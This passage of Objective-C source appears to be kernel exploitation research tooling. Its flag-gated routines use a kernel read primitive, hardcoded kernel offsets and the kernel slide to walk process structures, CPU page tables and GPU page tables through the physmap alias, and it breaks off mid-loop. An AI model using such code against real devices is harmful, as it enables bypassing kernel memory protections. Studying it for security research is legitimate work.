//   directly for the physmap alias and walks user + GPU page tables.
//   Launch with env GMMU_WALK14=1.
// ============================================================================
static BOOL RawRead(uint64_t addr, void *out, size_t size)
{
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t Canon47(uint64_t raw)
{
    uint64_t v = raw & 0x7FFFFFFFFFFFULL;
    if (v & (1ULL << 46)) v |= 0xFFFF800000000000ULL;
    return (v & ~0x0F00000000000000ULL) | (raw & 0x0F00000000000000ULL);
}

static uint64_t CanonK(uint64_t p)
{
    if (!p) return 0;
    return (p & 0x00ffffffffffffffULL) | 0xff00000000000000ULL;
}

static void GmmuWalk14Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk14") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK14") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK14 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk14.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            PLog(@"KRW ready slide=%#llx", slide);
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }

            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0;
                if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"PROC self=%#llx task=%#llx map=%#llx pmap=%#llx", selfProc, task, map, pmap);
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx canon47=%#llx",
                 rootVA, rootPA, delta, Canon47(rootVA));

            // vm_pages globals
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            PLog(@"VMGLOB firstPnum=%#x pagesPtr=%#llx pagesEnd=%#llx", firstPnum, pagesPtr, pagesEnd);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, gva);

            // user page table walk (16KB pages, 47-bit VA: shifts 36/25/14)
            const uint64_t tableMask = 0x0000ffffffffc000ULL;
            uint64_t tableVA = rootVA;
            uint64_t ptes[3] = {0,0,0};
            int ok = 1;
            for (int level = 0; level < 3; ++level) {
                uint64_t idx = (uva >> (level == 0 ? 36 : (level == 1 ? 25 : 14))) & 0x7ffULL;
                uint64_t e = 0;
                if (!RawRead(tableVA + idx * 8, &e, 8)) { ok = 0; PLog(@"walk read fail level=%d", level); break; }
                ptes[level] = e;
                if ((e & 3) != 3) { ok = 0; PLog(@"walk not valid level=%d e=%#llx", level, e); break; }
                if (level < 2) tableVA = (e & tableMask) + delta;
            }
            PLog(@"UWALK ok=%d L0=%#llx L1=%#llx L2=%#llx", ok, ptes[0], ptes[1], ptes[2]);
            uint64_t bufPA = (ok) ? (ptes[2] & tableMask) : 0;
            if (bufPA) {
                uint32_t pnum = (uint32_t)(bufPA >> 14);
                uint32_t idx = (pnum >= firstPnum) ? (pnum - firstPnum) : 0xffffffff;
                uint64_t meta = pagesPtr + (uint64_t)idx * 0x40ULL;
                PLog(@"BUF phys=%#llx managed=%d vm_page=%#llx", bufPA, pnum >= firstPnum ? 1 : 0, meta);
                if (pnum >= firstPnum) {
                    uint64_t raw[8] = {0};
                    if (RawRead(meta, raw, 64)) {
                        PLog(@"VMPAGE raw: %016llx %016llx %016llx %016llx",
                             raw[0], raw[1], raw[2], raw[3]);
                        PLog(@"VMPAGE raw2: %016llx %016llx %016llx %016llx",
                             raw[4], raw[5], raw[6], raw[7]);
                    } else PLog(@"VMPAGE read fail");
                }
            }

            // TTBAT ctx + GPU root page
            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            PLog(@"TTBAT=%#llx", TTBAT);
            uint64_t before[128], after[128];
            memset(before, 0, sizeof before);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &before[i], 8);
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=g; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            id<MTLBuffer> outb = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:outb offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            memset(after, 0, sizeof after);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &after[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c)
                if ((after[c*2] & 1) && !(before[c*2] & 1)) { slot = c; break; }
            uint64_t d0 = slot >= 0 ? after[slot*2] : 0;
            uint64_t gpuRootPA = d0 & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d d0=%016llx gpuRootPA=%#llx", slot, d0, gpuRootPA);

            if (gpuRootPA) {
                uint64_t alias = gpuRootPA + delta;
                uint64_t page[2048];
                memset(page, 0, sizeof page);
                if (RawRead(alias, page, 0x4000)) {
                    int nz = 0, valid = 0;
                    for (int i = 0; i < 2048; ++i) { if (page[i]) nz++; if ((page[i] & 3) == 3) valid++; }
                    PLog(@"GPUROOT alias=%#llx nz=%d valid=%d", alias, nz, valid);
                    int shown = 0;
                    for (int i = 0; i < 2048 && shown < 12; ++i)
                        if (page[i]) { PLog(@"  groot[%4d]=%016llx", i, page[i]); shown++; }
                    for (int i = 0; i < 2048; ++i)
                        if ((page[i] & tableMask) == bufPA && bufPA) PLog(@"  HIT groot[%d]=%016llx == bufPA", i, page[i]);
                } else {
                    PLog(@"GPUROOT read FAIL alias=%#llx err=%@", alias, krw_last_error());
                }
            }
            PLog(@"GMMU_WALK14 done");
            UATWriteReport(@"gmmu_walk14.log");
            exit(0);
        }
    });
}
__attribute__((constructor(119)))
static void GmmuWalk14Ctor(void){ GmmuWalk14Entry(); }

// ============================================================================
// GMMU_WALK15: page-table walk with 4KB-granule L2 (user VA layout) and
//   brute L2 table scan; also dumps GPU root entries' child tables.
//   GMMU_WALK14: L0/L1 valid, L2 entry 0 at shift14 idx 1710 -> likely
//   leaf table granule is 4KB (mask 0xfffffffff000) or different idx bits.
// ============================================================================
static void GmmuWalk15Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk15") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK15") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK15 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk15.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0;
                if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, (uint64_t)buf.gpuAddress);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            const uint64_t tm4k = 0x0000fffffffff000ULL;
            uint64_t l0idx = (uva >> 36) & 0x7ff;
            uint64_t l1idx = (uva >> 25) & 0x7ff;
            uint64_t l2idx = (uva >> 14) & 0x7ff;
            uint64_t e0 = 0, e1 = 0, e2 = 0;
            RawRead(rootVA + l0idx * 8, &e0, 8);
            uint64_t l1va = (e0 & tm) + delta;
            RawRead(l1va + l1idx * 8, &e1, 8);
            uint64_t l2va = (e1 & tm) + delta;
            PLog(@"PTE l0idx=%llu e0=%#llx l1va=%#llx l1idx=%llu e1=%#llx l2va=%#llx l2idx=%llu",
                 l0idx, e0, l1va, l1idx, e1, l2va, l2idx);
            RawRead(l2va + l2idx * 8, &e2, 8);
            PLog(@"PTE l2[e2] at %#llx = %#llx (4k-mask %#llx)", l2va + l2idx * 8, e2, e2 & tm4k);
            // dump first 8 entries of l2 table
            for (int i = 0; i < 8; ++i) {
                uint64_t e = 0; RawRead(l2va + (uint64_t)i * 8, &e, 8);
                PLog(@"  l2[%d]=%016llx", i, e);
            }
            // dump around l2idx
            for (int i = -2; i <= 2; ++i) {
                uint64_t idx = (uint64_t)((int64_t)l2idx + i);
                uint64_t e = 0; RawRead(l2va + idx * 8, &e, 8);
                PLog(@"  l2[%lld]=%016llx", idx, e);
            }
            // scan whole l2 table for buf-related physical pages (4k mask)
            uint64_t l2buf[2048];
            memset(l2buf, 0, sizeof l2buf);
            if (RawRead(l2va, l2buf, 0x4000)) {
                int nz = 0, v = 0;
                for (int i = 0; i < 2048; ++i) { if (l2buf[i]) nz++; if ((l2buf[i] & 3) == 3) v++; }
                PLog(@"L2TABLE nz=%d valid=%d", nz, v);
                int shown = 0;
                for (int i = 0; i < 2048 && shown < 20; ++i)
                    if (l2buf[i]) { PLog(@"  l2[%4d]=%016llx", i, l2buf[i]); shown++; }
            } else {
                PLog(@"L2TABLE read fail");
            }
            PLog(@"GMMU_WALK15 done");
            UATWriteReport(@"gmmu_walk15.log");
            exit(0);
        }
    });
}
__attribute__((constructor(120)))
static void GmmuWalk15Ctor(void){ GmmuWalk15Entry(); }

// ============================================================================
// GMMU_WALK16: read GPU root page (from TTBAT ctx d0) through physmap alias,
//   decode the GMMU leaf tables and find our MTLBuffer's GPU VA mapping.
//   From WALK14: GPU root page has 4 valid entries (indexes 1,7,16,47).
//   GPU VA = 0x10000080000 -> L0=16, L1=0, L2=32 (16KB granule, 3-level).
// ============================================================================
static void GmmuWalk16Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk16") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK16") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK16 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk16.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t gva = (uint64_t)buf.gpuAddress;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", (uint64_t)buf.contents, gva);

            // make ctx live
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=g; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            id<MTLBuffer> outb = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:outb offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            // find valid ctx with d0 matching our fresh slot: pick the last valid slot with ctx !=0..7 and changed
            int slot = -1;
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) { slot = c; }
            PLog(@"TTBAT=%#llx lastValidSlot=%d", TTBAT, slot);
            // dump all valid slots
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) PLog(@"  valid ctx[%d] d0=%016llx", c, w[c*2]);
            if (slot < 0) { PLog(@"no valid ctx"); exit(5); }
            uint64_t d0 = w[slot*2];
            uint64_t gpuRootPA = d0 & 0x3FFFFFFC000ULL;
            uint64_t alias = gpuRootPA + delta;
            PLog(@"CTX slot=%d gpuRootPA=%#llx alias=%#llx", slot, gpuRootPA, alias);

            uint64_t groot[2048]; memset(groot, 0, sizeof groot);
            if (!RawRead(alias, groot, 0x4000)) { PLog(@"groot read fail"); exit(6); }
            uint64_t l0idx = (gva >> 36) & 0x7ff;
            uint64_t l1idx = (gva >> 25) & 0x7ff;
            uint64_t l2idx = (gva >> 14) & 0x7ff;
            uint64_t e0 = groot[l0idx];
            PLog(@"GVA=%#llx l0idx=%llu e0=%016llx", gva, l0idx, e0);
            if ((e0 & 3) != 3) { PLog(@"l0 not valid"); exit(7); }
            uint64_t l1va = (e0 & 0x3FFFFFFC000ULL) + delta;
            uint64_t l1tbl[2048]; memset(l1tbl, 0, sizeof l1tbl);
            if (!RawRead(l1va, l1tbl, 0x4000)) { PLog(@"l1 read fail va=%#llx", l1va); exit(8); }
            uint64_t e1 = l1tbl[l1idx];
            PLog(@"l1va=%#llx l1idx=%llu e1=%016llx", l1va, l1idx, e1);
            int nz1 = 0, v1 = 0;
            for (int i = 0; i < 2048; ++i) { if (l1tbl[i]) nz1++; if ((l1tbl[i]&3)==3) v1++; }
            PLog(@"L1TABLE nz=%d valid=%d", nz1, v1);
            for (int i = 0; i < 2048 && i < 64; ++i) if (l1tbl[i]) PLog(@"  l1[%4d]=%016llx", i, l1tbl[i]);
            if ((e1 & 3) == 3) {
                uint64_t l2va = (e1 & 0x3FFFFFFC000ULL) + delta;
                uint64_t l2tbl[2048]; memset(l2tbl, 0, sizeof l2tbl);
                if (RawRead(l2va, l2tbl, 0x4000)) {
                    int nz2 = 0, v2 = 0;
                    for (int i = 0; i < 2048; ++i) { if (l2tbl[i]) nz2++; if ((l2tbl[i]&3)==3) v2++; }
                    PLog(@"L2TABLE va=%#llx nz=%d valid=%d leaf[l2idx=%llu]=%016llx",
                         l2va, nz2, v2, l2idx, l2tbl[l2idx]);
                    for (int i = 0; i < 2048; ++i) if (l2tbl[i]) PLog(@"  l2[%4d]=%016llx", i, l2tbl[i]);
                } else PLog(@"l2 read fail va=%#llx", l2va);
            }
            PLog(@"GMMU_WALK16 done");
            UATWriteReport(@"gmmu_walk16.log");
            exit(0);
        }
    });
}
__attribute__((constructor(121)))
static void GmmuWalk16Ctor(void){ GmmuWalk16Entry(); }

// ============================================================================
// GMMU_WALK17: fix table-base offset. pmap rootVA has low 0xc00 (root table
//   VA is not page-aligned as read; page-align base and use delta from
//   aligned base). Walk user L0/L1/L2 with page-aligned root and locate the
//   leaf PTE for our buffer VA, then read its physical page via physmap.
// ============================================================================
static void GmmuWalk17Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk17") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK17") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK17 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk17.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t rootBase = rootVA & ~0x3fffULL;
            uint64_t delta = rootBase - rootPA;
            PLog(@"ROOT rootVA=%#llx rootBase=%#llx rootPA=%#llx delta=%#llx",
                 rootVA, rootBase, rootPA, delta);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, (uint64_t)buf.gpuAddress);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t l0idx = (uva >> 36) & 0x7ff;
            uint64_t l1idx = (uva >> 25) & 0x7ff;
            uint64_t l2idx = (uva >> 14) & 0x7ff;
            uint64_t e0 = 0, e1 = 0, e2 = 0;
            RawRead(rootBase + l0idx * 8, &e0, 8);
            uint64_t l1va = (e0 & tm) + delta;
            RawRead(l1va + l1idx * 8, &e1, 8);
            uint64_t l2va = (e1 & tm) + delta;
            RawRead(l2va + l2idx * 8, &e2, 8);
            PLog(@"WALK l0idx=%llu e0=%#llx l1va=%#llx l1idx=%llu e1=%#llx l2va=%#llx l2idx=%llu e2=%#llx",
                 l0idx, e0, l1va, l1idx, e1, l2va, l2idx, e2);
            if ((e2 & 3) == 3) {
                uint64_t pa = e2 & tm;
                uint64_t alias = pa + delta;
                PLog(@"LEAF e2=%#llx pa=%#llx alias=%#llx", e2, pa, alias);
                uint64_t word = 0;
                if (RawRead(alias, &word, 8)) {
                    PLog(@"ALIAS first8=%#llx (cpu buf first8=%#llx)",
                         word, *(uint64_t *)buf.contents);
                } else PLog(@"ALIAS read fail");
            } else {
                PLog(@"LEAF not valid; dump l2 table first 16 nonzero");
                uint64_t tbl[2048]; memset(tbl, 0, sizeof tbl);
                if (RawRead(l2va, tbl, 0x4000)) {
                    int shown = 0;
                    for (int i = 0; i < 2048 && shown < 16; ++i)
                        if (tbl[i]) { PLog(@"  l2[%4d]=%016llx", i, tbl[i]); shown++; }
                }
            }
            PLog(@"GMMU_WALK17 done");
            UATWriteReport(@"gmmu_walk17.log");
            exit(0);
        }
    });
}
__attribute__((constructor(122)))
static void GmmuWalk17Ctor(void){ GmmuWalk17Entry(); }

// ============================================================================
// GMMU_WALK18: touch the buffer on GPU first (Metal maps buffers lazily),
//   then walk every valid ctx root to find which ctx maps our GPU VA, read
//   the leaf PA via physmap alias, verify content == CPU canary; then scan
//   our process pmap for the same PA to locate the user PTE.
// ============================================================================
static void GmmuWalk18Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk18") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK18") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK18 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk18.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t canary = 0xCAFE18181818BEEFULL;
            ((uint64_t *)buf.contents)[0] = canary;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, canary);

            // Touch buf on GPU with a compute kernel (read + write back).
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] = o[0] ^ 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                PLog(@"GPU touch status=%lu first=%#llx", (unsigned long)cb.status, ((uint64_t*)buf.contents)[0]);
            } else {
                PLog(@"pso fail err=%@", err);
            }
            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t g_l0 = (gva >> 36) & 0x7ff;
            uint64_t g_l1 = (gva >> 25) & 0x7ff;
            uint64_t g_l2 = (gva >> 14) & 0x7ff;
            PLog(@"GVA idx l0=%llu l1=%llu l2=%llu", g_l0, g_l1, g_l2);
            uint64_t foundPA = 0; int foundCtx = -1;
            for (int c = 0; c < 64; ++c) {
                if (!(w[c*2] & 1)) continue;
                uint64_t root = w[c*2] & 0x3FFFFFFC000ULL;
                uint64_t rva = root + delta;
                uint64_t groot[2048]; memset(groot, 0, sizeof groot);
                if (!RawRead(rva, groot, 0x4000)) continue;
                uint64_t e0 = groot[g_l0];
                if ((e0 & 3) != 3) continue;
                uint64_t l1tbl[2048]; memset(l1tbl, 0, sizeof l1tbl);
                if (!RawRead((e0 & tm) + delta, l1tbl, 0x4000)) continue;
                uint64_t e1 = l1tbl[g_l1];
                if ((e1 & 3) != 3) continue;
